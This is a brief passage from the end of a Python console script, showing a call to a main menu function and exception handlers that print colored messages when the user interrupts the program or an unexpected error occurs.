            time.sleep(2)
        
        main_menu()
    
    except KeyboardInterrupt:
        print(f"\n{Colors.RED}[!] Program terminated by user{Colors.END}")
    except Exception as e:
        print(f"{Colors.RED}[!] Unexpected error: {e}{Colors.END}")
